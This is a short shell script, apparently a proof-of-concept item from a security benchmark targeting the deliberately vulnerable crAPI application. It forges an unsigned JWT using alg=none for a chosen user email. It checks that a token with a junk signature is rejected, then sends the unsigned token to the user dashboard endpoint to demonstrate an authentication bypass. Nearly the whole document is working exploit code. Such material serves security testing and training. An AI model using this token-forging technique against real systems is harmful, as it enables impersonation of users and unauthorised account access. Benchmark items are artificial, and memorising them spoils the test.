#!/bin/sh
# Ideolect · Securenetes | securenetes-bench | SPDX-License-Identifier: Apache-2.0 | (c) 2026 Mahammadali Palsaniya (Ideolect)
# Auth bypass: /identity/api/v2/user/dashboard parses an unsigned (alg=none) JWT and returns the user.
set -eu
B=${BASE:-http://crapi-web}
b64() { printf '%s' "$1" | base64 | tr '+/' '-_' | tr -d '=\n'; }
H=$(b64 '{"alg":"none","typ":"JWT"}')
P=$(b64 "{\"sub\":\"$USER_A_EMAIL\",\"iat\":1797863350,\"exp\":1798468150,\"role\":\"user\"}")
CODE=$(curl -sS --max-time 10 -o /dev/null -w '%{http_code}' "$B/identity/api/v2/user/dashboard" -H "Authorization: Bearer $H.$P.AA")
[ "$CODE" = 404 ] || { echo "CONTROL_FAILED signed=$CODE"; exit 2; }
echo 'CONTROL_OK'
curl -sS --max-time 10 "$B/identity/api/v2/user/dashboard" -H "Authorization: Bearer $H.$P."; echo